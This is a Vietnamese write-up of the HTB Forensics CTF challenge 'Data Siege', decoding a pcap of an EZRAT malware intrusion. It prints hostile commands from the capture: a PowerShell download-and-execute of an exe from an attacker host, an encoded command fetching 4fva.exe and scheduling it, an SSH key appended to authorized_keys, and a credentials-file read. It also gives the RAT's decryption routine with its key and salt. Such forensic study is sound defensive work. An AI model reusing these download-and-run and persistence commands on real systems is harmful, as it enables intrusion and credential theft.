---
title: "Data Siege"
description: "It was a tranquil night in the Phreaks headquarters, when the entire district erupted in chaos. Unknown assailants, rumored to be a rogue foreign faction, have..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Medium"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Medium"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcap tên `capture.pcap`.
* **Description:** Đó là một đêm yên tĩnh tại trụ sở The Phreaks, cho đến khi cả khu vực rơi vào hỗn loạn. Những kẻ tấn công không rõ danh tính, được đồn là một phe nổi loạn bên ngoài, đã xâm nhập vào hệ thống nhắn tin và hạ tầng trọng yếu của thành phố. Các tín hiệu nhiễu loạn phát tán thông tin sai lệch và làm gián đoạn kênh liên lạc. Chúng ta cần tìm hiểu những dữ liệu nào đã bị lấy đi trong cuộc tấn công này để giành lại quyền kiểm soát hạ tầng liên lạc. Lưu ý: Flag được chia làm 3 phần.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
File pcap khá nhỏ nên mình xem thẳng qua các TCP stream để biết chuyện gì đã xảy ra. Ở stream 2 và 3, mình thấy vài thứ khá thú vị:

![](/images/posts/data-siege/pic1.png)

Có một gói GET từ một ứng dụng chạy bằng Java, yêu cầu tải payload `.xml` từ server của attacker tại IP `10.10.10.21`, port `8080`.

Bên trong payload xml là ý đồ của attacker:

```xml
<value>cmd.exe</value>
<value>/c</value>
<value><![CDATA[powershell Invoke-WebRequest 'http://10.10.10.21:8000/aQ4caZ.exe' -OutFile 'C:\temp\aQ4caZ.exe'; Start-Process 'c:\temp\aQ4caZ.exe']]></value>
```

Hắn tải một file exe tên `aQ4caZ.exe` từ một port khác trên server của mình, lưu vào `C:\temp`, rồi chạy ngay sau khi tải xong.

Ở stream tiếp theo, ta thấy malware đã được tải xuống:

![](/images/posts/data-siege/pic2.png)

Trong TCP stream 5, có khá nhiều payload trông giống chuỗi mã hóa base64, nhưng không phải cái nào cũng là base64 hợp lệ:

![](/images/posts/data-siege/pic3.png)

![](/images/posts/data-siege/pic4.png)

Tuy nhiên, bên trong có một lệnh PowerShell:
```powershell
powershell.exe -encoded "CgAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABTAHkAcwB0AGUAbQAuAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABGAGkAbABlACgAIgBoAHQAdABwAHMAOgAvAC8AdwBpAG4AZABvAHcAcwBsAGkAdgBlAHUAcABkAGEAdABlAHIALgBjAG8AbQAvADQAZgB2AGEALgBlAHgAZQAiACwAIAAiAEMAOgBcAFUAcwBlAHIAcwBcAHMAdgBjADAAMQBcAEEAcABwAEQAYQB0AGEAXABSAG8AYQBtAGkAbgBnAFwANABmAHYAYQAuAGUAeABlACIAKQAKAAoAJABhAGMAdABpAG8AbgAgAD0AIABOAGUAdwAtAFMAYwBoAGUAZAB1AGwAZQBkAFQAYQBzAGsAQQBjAHQAaQBvAG4AIAAtAEUAeABlAGMAdQB0AGUAIAAiAEMAOgBcAFUAcwBlAHIAcwBcAHMAdgBjADAAMQBcAEEAcABwAEQAYQB0AGEAXABSAG8AYQBtAGkAbgBnAFwANABmAHYAYQAuAGUAeABlACIACgAKACQAdAByAGkAZwBnAGUAcgAgAD0AIABOAGUAdwAtAFMAYwBoAGUAZAB1AGwAZQBkAFQAYQBzAGsAVAByAGkAZwBnAGUAcgAgAC0ARABhAGkAbAB5ACAALQBBAHQAIAAyADoAMAAwAEEATQAKAAoAJABzAGUAdAB0AGkAbgBnAHMAIAA9ACAATgBlAHcALQBTAGMAaABlAGQAdQBsAGUAZABUAGEAcwBrAFMAZQB0AHQAaQBuAGcAcwBTAGUAdAAKAAoAIwAgADMAdABoACAAZgBsAGEAZwAgAHAAYQByAHQAOgAKAAoAUgBlAGcAaQBzAHQAZQByAC0AUwBjAGgAZQBkAHUAbABlAGQAVABhAHMAawAgAC0AVABhAHMAawBOAGEAbQBlACAAIgAwAHIAMwBkAF8AMQBuAF8ANwBoADMAXwBoADMANABkAHEAdQA0AHIANwAzAHIANQB9ACIAIAAtAEEAYwB0AGkAbwBuACAAJABhAGMAdABpAG8AbgAgAC0AVAByAGkAZwBnAGUAcgAgACQAdAByAGkAZwBnAGUAcgAgAC0AUwBlAHQAdABpAG4AZwBzACAAJABzAGUAdAB0AGkAbgBnAHMACgA="
```
Đây là chuỗi base64 hợp lệ duy nhất giữa một rừng chuỗi giả, vì nó được truyền vào flag `-encoded` của PowerShell. Dùng CyberChef decode ra, mình lấy được phần thứ ba của flag:

![](/images/posts/data-siege/pic5.png)

* Phần thứ ba của flag là: `0r3d_1n_7h3_h34dqu4r73r5}`

Với các chuỗi base64 còn lại, đến đây khá rõ là attacker đã dùng mã hóa riêng để obfuscate traffic, dấu hiệu rõ ràng cho thấy attacker đã thiết lập kênh Command and Control (C2) tới server của hắn.

Giờ artifact duy nhất ta có là file malware, nên phân tích nó thôi. Chạy lệnh `file` ta biết đây là một ứng dụng `.NET`:

![](/images/posts/data-siege/pic6.png)

Vì là .NET assembly nên mình dùng dnSpy để phân tích tiếp.

Malware có 5 namespace; đầu tiên mình kiểm tra `EZRATClient`, bên trong có class tên `Decrypt`, có vẻ nó xử lý phần giải mã? Xem thử:

![](/images/posts/data-siege/pic7.png)

```c#
public static string Decrypt(string cipherText)
{
	string result;
	try
	{
		string encryptKey = Constantes.EncryptKey;
		byte[] array = Convert.FromBase64String(cipherText);
		using (Aes aes = Aes.Create())
		{
			Rfc2898DeriveBytes rfc2898DeriveBytes = new Rfc2898DeriveBytes(encryptKey, new byte[]
			{
				86,
				101,
				114,
				121,
				95,
				83,
				51,
				99,
				114,
				51,
				116,
				95,
				83
			});
			aes.Key = rfc2898DeriveBytes.GetBytes(32);
			aes.IV = rfc2898DeriveBytes.GetBytes(16);
			using (MemoryStream memoryStream = new MemoryStream())
			{
				using (CryptoStream cryptoStream = new CryptoStream(memoryStream, aes.CreateDecryptor(), CryptoStreamMode.Write))
				{
					cryptoStream.Write(array, 0, array.Length);
					cryptoStream.Close();
				}
				cipherText = Encoding.Default.GetString(memoryStream.ToArray());
			}
		}
		result = cipherText;
	}
	catch (Exception ex)
	{
		Console.WriteLine(ex.Message);
		Console.WriteLine("Cipher Text: " + cipherText);
		result = "error";
	}
	return result;
}
```

Rõ ràng malware dùng AES decrypt sau khi decode chuỗi base64, nhưng key và IV lại được lấy từ một class tên `rfc2898DeriveBytes`. Ban đầu mình tưởng đây là tên ngẫu nhiên do attacker đặt, nhưng tìm hiểu chút thì nó là một class chuẩn của `.NET`, bạn có thể đọc thêm tại đây: [system.security.cryptography.rfc2898derivebytes](https://learn.microsoft.com/en-us/dotnet/api/system.security.cryptography.rfc2898derivebytes?view=net-10.0):

![](/images/posts/data-siege/pic8.png)

**Rfc2898DeriveBytes** nhận một password, một salt và số vòng lặp (iteration count), sau đó sinh khóa dẫn xuất PBKDF2 thông qua các lời gọi method `GetBytes`.

Ở malware này, attacker dùng thuật toán băm `HMACSHA1`, số vòng lặp `1000`, password là `VYAemVeO3zUDTL6N62kVA` được hardcode trong class `Constantes` của `EZRATClient.Utils`, còn salt là mảng byte hardcode trong class Decrypt ở trên, dùng recipe From Decimal trong CyberChef ra được `Very_S3cr3t_S`:

![](/images/posts/data-siege/pic9.png)

![](/images/posts/data-siege/pic10.png)

Đủ thông tin rồi, ta dùng CyberChef để tính PBKDF2 derived key. Vì ta cần 32 byte cho AES key và 16 byte cho AES IV, nên kích thước derived key sẽ là 384 (tương ứng 8 * 48 bit):

![](/images/posts/data-siege/pic11.png)

Có AES key và IV rồi, ta dễ dàng giải mã toàn bộ traffic bằng CyberChef như sau:

![](/images/posts/data-siege/pic12.png)

![](/images/posts/data-siege/pic13.png)

Toàn bộ traffic sau khi giải mã trông như sau:
```bash
getinfo-0


procview;


cmd;C:\;hostname


cmd;C:\;whoami


cmd;C:\;echo ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCwyPZCQyJ/s45lt+cRqPhJj5qrSqd8cvhUaDhwsAemRey2r7Ta+wLtkWZobVIFS4HGzRobAw9s3hmFaCKI8GvfgMsxDSmb0bZcAAkl7cMzhA1F418CLlghANAPFM6Aud7DlJZUtJnN2BiTqbrjPmBuTKeBxjtI0uRTXt4JvpDKx9aCMNEDKGcKVz0KX/hejjR/Xy0nJxHWKgudEz3je31cVow6kKqp3ZUxzZz9BQlxU5kRp4yhUUxo3Fbomo6IsmBydqQdB+LbHGURUFLYWlWEy+1otr6JBwpAfzwZOYVEfLypl3Sjg+S6Fd1cH6jBJp/mG2R2zqCKt3jaWH5SJz13 HTB{c0mmun1c4710n5 >> C:\Users\svc01\.ssh\authorized_keys


cmd;C:\;dir C:\Users\svc01\Documents


cmd;C:\;type C:\Users\svc01\Documents\credentials.txt


lsdrives


lsfiles


lsfiles-C:\


lsfiles-C:\temp\


upfile;C:\temp\4AcFrqA.ps1


infoback;0;10.10.10.22|SRV01|SRV01\svc01|Windows 10 Enterprise Evaluation|0.1.6.1


procview;svchost¦2060;svchost¦5316;ApplicationFrameHost¦4920;csrss¦388;svchost¦1372;svchost¦832;VBoxTray¦2748;fontdrvhost¦684;services¦576;svchost¦3528;lsass¦584;svchost¦6872;svchost¦1552;spoolsv¦1748;VBoxService¦1156;svchost¦760;conhost¦4108;svchost¦1152;dllhost¦6864;svchost¦2528;svchost¦1936;Memory Compression¦1428;RuntimeBroker¦4692;svchost¦4112;svchost¦1932;svchost¦748;smss¦284;svchost¦1140;svchost¦6852;svchost¦2320;MicrosoftEdge¦5076;svchost¦1332;svchost¦740;svchost¦3888;conhost¦4896;dwm¦340;java¦6052;svchost¦928;svchost¦3488;YourPhone¦1320;svchost¦1516;dllhost¦4204;SearchUI¦4664;svchost¦328;winlogon¦524;SgrmBroker¦6628;svchost¦2096;svchost¦1504;cmd¦2488;svchost¦1304;NisSrv¦2336;MicrosoftEdgeSH¦5636;svchost¦1104;browser_broker¦4592;svchost¦1100;svchost¦5284;explorer¦4052;svchost¦1164;svchost¦2076;svchost¦1680;aQ4caZ¦7148;svchost¦692;svchost¦100;dumpcap¦3516;MsMpEng¦2260;RuntimeBroker¦4820;svchost¦1272;Microsoft.Photos¦6392;svchost¦3436;fontdrvhost¦676;cmd¦84;taskhostw¦3628;RuntimeBroker¦6188;RuntimeBroker¦1384;java¦7028;MicrosoftEdgeCP¦5592;svchost¦1256;svchost¦3816;csrss¦464;Registry¦68;sihost¦3416;SecurityHealthSystray¦3156;svchost¦6368;svchost¦6564;wininit¦456;ctfmon¦3940;svchost¦1636;SecurityHealthService¦844;svchost¦1040;svchost¦2024;svchost¦6980;svchost¦1628;svchost¦1824;svchost¦1288;wlms¦2216;RuntimeBroker¦5564;svchost¦5364;svchost¦1620;svchost¦2012;svchost¦396;svchost¦6540;RuntimeBroker¦6780;WindowsInternal.ComposableShell.Experiences.TextInput.InputApp¦2200;svchost¦1604;svchost¦788;svchost¦1400;uhssvc¦6824;SearchIndexer¦5532;svchost¦4940;svchost¦3560;svchost¦1392;svchost¦1588;svchost¦1784;wrapper¦2176;svchost¦2568;ShellExperienceHost¦4536;System¦4;conhost¦2368;OneDrive¦1184;svchost¦1472;Idle¦0;


cmd;C:\;srv01



cmd;C:\;srv01\svc01



cmd;C:\;


cmd;C:\; Volume in drive C is Windows 10
 Volume Serial Number is B4A6-FEC6

 Directory of C:\Users\svc01\Documents

02/28/2024  07:13 AM    <DIR>          .
02/28/2024  07:13 AM    <DIR>          ..
02/28/2024  05:14 AM                76 credentials.txt
               1 File(s)             76 bytes
               2 Dir(s)  24,147,230,720 bytes free



cmd;C:\;Username: svc01
Password: Passw0rdCorp5421

2nd flag part: _h45_b33n_r357


lsdrives;C:\|


lsfiles;C:\;$Recycle.Bin¦2|BGinfo¦2|Boot¦2|Documents and Settings¦2|PerfLogs¦2|Program Files¦2|Program Files (x86)¦2|ProgramData¦2|Recovery¦2|System Volume Information¦2|temp¦2|Users¦2|Windows¦2|bootmgr¦1¦408364|BOOTNXT¦1¦1|BOOTSECT.BAK¦1¦8192|bootTel.dat¦1¦80|pagefile.sys¦1¦738197504|swapfile.sys¦1¦268435456|


lsfiles;C:\temp\;aQ4caZ.exe¦1¦29184|


upfilestop;
```

Danh sách các hành động của attacker:
1. Khảo sát máy (Host survey):
```bash
getinfo
procview
hostname
whoami
```
2. Thiết lập SSH persistence/access bằng cách nối public key vào: `C:\Users\svc01\.ssh\authorized_keys`
3. Liệt kê và đọc file credentials: `C:\Users\svc01\Documents\credentials.txt`
   * Credentials bị lộ: `Username`: svc01, `Password`: Passw0rdCorp5421
4. Liệt kê filesystem và thấy: `C:\temp\aQ4caZ.exe`
5. Upload một script PowerShell: `upfile;C:\temp\4AcFrqA.ps1`
6. Script PowerShell tải payload mới từ `https://windowsliveupdater.com/4fva.exe` và lưu vào `C:\Users\svc01\AppData\Roaming\4fva.exe`


## 3. Solution
1. **Kết quả:** Flag là `HTB{c0mmun1c4710n5_h45_b33n_r3570r3d_1n_7h3_h34dqu4r73r5}`
